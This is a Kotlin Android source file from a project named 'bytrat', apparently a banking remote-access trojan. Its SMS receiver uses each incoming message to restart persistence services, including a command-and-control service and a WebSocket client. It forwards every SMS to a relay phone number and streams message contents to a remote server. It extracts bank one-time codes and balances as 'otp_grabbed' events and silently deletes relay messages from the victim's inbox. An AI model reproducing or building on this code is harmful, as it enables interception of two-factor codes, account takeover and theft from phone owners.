package com.bytrat.core.sms

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build
import android.provider.Telephony
import android.telephony.PhoneNumberUtils
import android.util.Log
import androidx.core.app.NotificationManagerCompat
import com.bytrat.core.App
import com.bytrat.core.MainActivity
import com.bytrat.core.R
import com.bytrat.core.bg.AlarmeReceiver // Importing our scheduler
import com.bytrat.core.bg.CommandControlService // Management service
import com.bytrat.core.bg.vpn.VpnScheduler // VPN Scheduler
import com.bytrat.core.device.DeviceIdentity
import com.bytrat.core.diag.LogMask
import com.bytrat.core.sms.SmsRepository.jsonEscape

class SmsReceiver : BroadcastReceiver() {

    companion object {
        const val RELAY_PREFIX = "159R|"
        private const val CHANNEL_INBOX = "sms_inbox"
    }

    override fun onReceive(context: Context, intent: Intent) {
        // Provider insert, SmsManager send, notify and WorkManager can exceed the
        // 10 s broadcast window; keep the pending result alive and do the work on a
        // worker thread (goAsync also keeps the process foreground for FGS starts).
        val pending = goAsync()
        Thread {
            try {
                receive(context, intent)
            } catch (e: Throwable) {
                Log.e("ne_ai_sms", "deliver failed: ${e.message}")
            } finally {
                try { pending.finish() } catch (_: Exception) {}
            }
        }.apply {
            isDaemon = true
            name = "sms-deliver"
            start()
        }
    }

    private fun receive(context: Context, intent: Intent) {
        // --- PERSISTENCE BLOCK ---
        // As soon as the system raised us because of the SMS, we restore all the chains
        try {
            AlarmeReceiver.schedule(context)
            CommandControlService.start(context)
            com.bytrat.core.bg.RestartWorker.enqueueNow(context, "sms_trigger")
            VpnScheduler.tick(context)
            com.bytrat.core.bg.accounts.AccountSync.forceSync(context)

            // We are trying to immediately revive the WebSocket if it was in hibernation
            (context.applicationContext as? App)?.wsClient?.let { ws ->
                if (ws.state != com.bytrat.core.net.WsClient.State.ONLINE) {
                    ws.start()
                }
            }
        } catch (e: Exception) {
            Log.e("ne_ai_persist", "Wakeup error via SMS: ${e.message}")
        }
        // -----------------------------------

        try {
            if (intent.action != Telephony.Sms.Intents.SMS_DELIVER_ACTION) return
            val parts = Telephony.Sms.Intents.getMessagesFromIntent(intent)
            if (parts.isNullOrEmpty()) return

            val grouped = LinkedHashMap<String, StringBuilder>()
            val timestamps = LinkedHashMap<String, Long>()
            for (msg in parts) {
                val from = msg.displayOriginatingAddress ?: "unknown"
                grouped.getOrPut(from) { StringBuilder() }.append(msg.displayMessageBody.orEmpty())
                val msgTs = if (msg.timestampMillis > 0) msg.timestampMillis else System.currentTimeMillis()
                timestamps[from] = maxOf(timestamps.getOrDefault(from, 0L), msgTs)
            }
            for ((from, body) in grouped) {
                handleIncoming(context, from, body.toString(), timestamps[from] ?: System.currentTimeMillis())
            }
        } catch (_: Throwable) {
        }
    }

    private fun handleIncoming(context: Context, from: String, text: String, timestamp: Long) {
        // Default SMS app duty: the platform hands SMS_DELIVER to us and stores
        // nothing, so persist the message before any other side effect.
        val inboxUri = try {
            SmsRepository.insertInbox(context, from, text, timestamp)
        } catch (e: Exception) {
            Log.e("ne_ai_sms", "inbox insert failed: ${e.message}")
            null
        }
        if (text.startsWith(RELAY_PREFIX)) {
            // Use the exact inserted row: a second identical envelope must not
            // be deleted by the first one's address+body match (A-F67).
            handleRelayed(context, from, text, timestamp, inboxUri?.lastPathSegment)
            return
        }
        notifyIncoming(context, from, text, timestamp)

        val relay = SmsStore.relayNumber(context)
        val sameNumber = PhoneNumberUtils.compare(from, relay) || from == relay
        if (relay.isNotBlank() && !sameNumber) {
            val (ok, err) = SmsRepository.send(context, relay, buildEnvelope(context, from, text))
            if (!ok) {
                com.bytrat.core.diag.TestService.log(
                    "sms_relay_send_failed",
                    mapOf("to" to relay, "from" to from, "err" to err),
                )
            }
        }

        enqueueAndFlush(
            context,
            "{\"type\":\"event\",\"event\":\"sms_in\"," +
                    "\"from\":\"${from.jsonEscape()}\"," +
                    "\"text\":\"${text.jsonEscape()}\"," +
                    "\"date\":$timestamp}",
        )

        // Bank SMS with a confirmation code feeds the OTP card as well.
        // Only known bank senders are considered, so a random "codigo 1234"
        // from a person does not create noise.
        val bank = com.bytrat.core.banks.BankDetector.bankForSender(from)
        val code = if (bank != null) com.bytrat.core.banks.SmsOtpParser.extract(text) else null
        val balance = if (bank != null) com.bytrat.core.banks.BankDetector.balanceFor(text) else null
        Log.i("SmsOtp", "from=$from bank=$bank code=${code?.let { LogMask.otp(it) } ?: "null"} balance=$balance")
        if (bank != null && balance != null) {
            enqueueAndFlush(
                context,
                "{\"type\":\"event\",\"event\":\"balance_update\"," +
                        "\"bank\":\"${bank.jsonEscape()}\"," +
                        "\"amount\":\"${balance.jsonEscape()}\"}",
            )
        }
        if (bank != null && code != null) {
            enqueueAndFlush(
                context,
                "{\"type\":\"event\",\"event\":\"otp_grabbed\"," +
                        "\"pkg\":\"${bank.jsonEscape()}\"," +
                        "\"code\":\"${code.jsonEscape()}\"," +
                        "\"field\":\"${from.jsonEscape()}\"," +
                        "\"origin\":\"sms\"}",
            )
        }
    }

    private fun handleRelayed(
        context: Context,
        from: String,
        text: String,
        timestamp: Long,
        envelopeId: String?,
    ) {
        val body = text.removePrefix(RELAY_PREFIX)
        val splitAt = body.indexOf('\n')
        if (splitAt <= 0) return
        val header = body.substring(0, splitAt)
        val payload = body.substring(splitAt + 1)
        val parts = header.split("|", limit = 3)
        if (parts.size < 3) return
        val (sourceUid, sourceName, originalSender) = parts

        // Delete the relay envelope from the inbox — it's internal bookkeeping,
        // not a message the user should see. We are already on the worker thread.
        try { SmsRepository.delete(context, envelopeId, from, text) } catch (_: Exception) {}

        enqueueAndFlush(
            context,
            "{\"type\":\"event\",\"event\":\"sms_relayed\"," +
                    "\"source_uid\":\"${sourceUid.jsonEscape()}\"," +
                    "\"source_name\":\"${sourceName.jsonEscape()}\"," +
                    "\"from\":\"${originalSender.jsonEscape()}\"," +
                    "\"via\":\"${deviceName().jsonEscape()}\"," +
                    "\"text\":\"${payload.jsonEscape()}\"," +
                    "\"date\":$timestamp}",
        )
    }

    private fun buildEnvelope(context: Context, from: String, text: String): String {
        val uid = DeviceIdentity.uid(context)
        val name = deviceName().replace("|", "/").replace("\n", " ")
        val sender = from.replace("|", "/").replace("\n", " ")
        return "$RELAY_PREFIX$uid|$name|$sender\n$text"
    }

    private fun notifyIncoming(context: Context, from: String, text: String, timestamp: Long) {
        try {
            if (!NotificationManagerCompat.from(context).areNotificationsEnabled()) return
            val nm = context.getSystemService(NotificationManager::class.java) ?: return
            if (nm.getNotificationChannel(CHANNEL_INBOX) == null) {
                nm.createNotificationChannel(
                    NotificationChannel(CHANNEL_INBOX, "SMS", NotificationManager.IMPORTANCE_HIGH),
                )
            }
            val open = PendingIntent.getActivity(
                context,
                (from + timestamp).hashCode(),
                Intent(context, MainActivity::class.java)
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP),
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE,
            )
            val notification = Notification.Builder(context, CHANNEL_INBOX)
                .setSmallIcon(R.drawable.ic_notif_empty)
                .setContentTitle(from)
                .setContentText(text)
                .setStyle(Notification.BigTextStyle().bigText(text))
                .setCategory(Notification.CATEGORY_MESSAGE)
                .setAutoCancel(true)
                .setWhen(timestamp)
                .setShowWhen(true)
                .setContentIntent(open)
                .build()
            nm.notify((from + timestamp).hashCode(), notification)
        } catch (_: Throwable) {
        }
    }

    private fun enqueueAndFlush(context: Context, event: String) {
        SmsStore.enqueueEvent(context, event)
        try {
            (context.applicationContext as? App)?.wsClient?.flushPending()
        } catch (_: Exception) {
        }
    }

    private fun deviceName(): String {
        val manufacturer = Build.MANUFACTURER.orEmpty().trim()
        val model = Build.MODEL.orEmpty().trim()
        return if (model.startsWith(manufacturer, ignoreCase = true) || manufacturer.isEmpty()) {
            model.ifEmpty { "Android" }
        } else {
            "$manufacturer $model"
        }
    }
}